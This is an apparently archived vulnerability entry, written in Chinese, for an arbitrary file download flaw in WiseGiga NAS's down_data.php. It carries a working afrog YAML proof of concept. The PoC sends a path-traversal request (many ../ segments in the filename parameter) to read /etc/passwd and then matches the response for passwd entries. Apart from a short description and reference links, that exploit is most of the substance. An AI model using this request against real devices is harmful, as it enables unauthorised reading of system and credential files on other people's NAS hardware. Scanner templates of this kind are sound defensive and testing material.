---
title: 'wisegiga-nas-down-data-php-file-read: WiseGiga NAS down_data.php 任意文件下载漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: WiseGiga NAS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wisegiga-nas-down-data-php-file-read.yaml
biupoc_url: https://poc.biu.life/ti/ojbQT2TEgpzpEU7t6XbyV7EQc8iNonk5iuU3tRQ8KFJ2qB1hTvx6rOVnkyygyLEIpe5v4rmKj93QY6qq1r27QRiCMHgvTYTooIzOnFarT8M0u4USa5nF-CyCg_z1VPAdxkn6ZHVDeyRkveXo
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/WiseGiga-NAS-down_data.php-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2022-3758.html
- https://www.exploit-db.com/exploits/42651
- https://github.com/Threekiii/Awesome-POC
- https://github.com/0day404/vulnerability-poc
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://cve.imfht.com/poc_detail/5bc0d20691c34c5d0ba8697047086dc3dd6d22bc
---

# wisegiga-nas-down-data-php-file-read: WiseGiga NAS down_data.php 任意文件下载漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ojbQT2TEgpzpEU7t6XbyV7EQc8iNonk5iuU3tRQ8KFJ2qB1hTvx6rOVnkyygyLEIpe5v4rmKj93QY6qq1r27QRiCMHgvTYTooIzOnFarT8M0u4USa5nF-CyCg_z1VPAdxkn6ZHVDeyRkveXo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WiseGiga NAS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WISEGIGA NAS down_data.php 存在任意文件下载漏洞，由于 /down_data.php 页面 filename 参数过滤不严，导致可以读取系统敏感文件app="WISEGIGA-NAS"

## PoC

```yaml
id: wisegiga-nas-down-data-php-file-read

info:
  name: WiseGiga NAS down_data.php 任意文件下载漏洞
  author: zan8in
  severity: critical
  description: |
    WISEGIGA NAS down_data.php 存在任意文件下载漏洞，由于 /down_data.php 页面 filename 参数过滤不严，导致可以读取系统敏感文件
    app="WISEGIGA-NAS"
  reference:
    - http://wiki.peiqi.tech/wiki/webapp/WiseGiga/WiseGiga%20NAS%20down_data.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.html


rules:
  r0:
    request:
      method: GET
      path: /down_data.php?filename=../../../../../../../../../../../../../../etc/passwd
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_wisegiga-nas-down-data-php-file-read-wisegiga-nas-down-data-php-任意文件下载漏洞.yaml`](../../pocs/2025/2025_wisegiga-nas-down-data-php-file-read-wisegiga-nas-down-data-php-任意文件下载漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wisegiga-nas-down-data-php-file-read.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/WiseGiga-NAS-down_data.php-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2022-3758.html
- https://www.exploit-db.com/exploits/42651
- https://github.com/Threekiii/Awesome-POC
- https://github.com/0day404/vulnerability-poc
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://cve.imfht.com/poc_detail/5bc0d20691c34c5d0ba8697047086dc3dd6d22bc
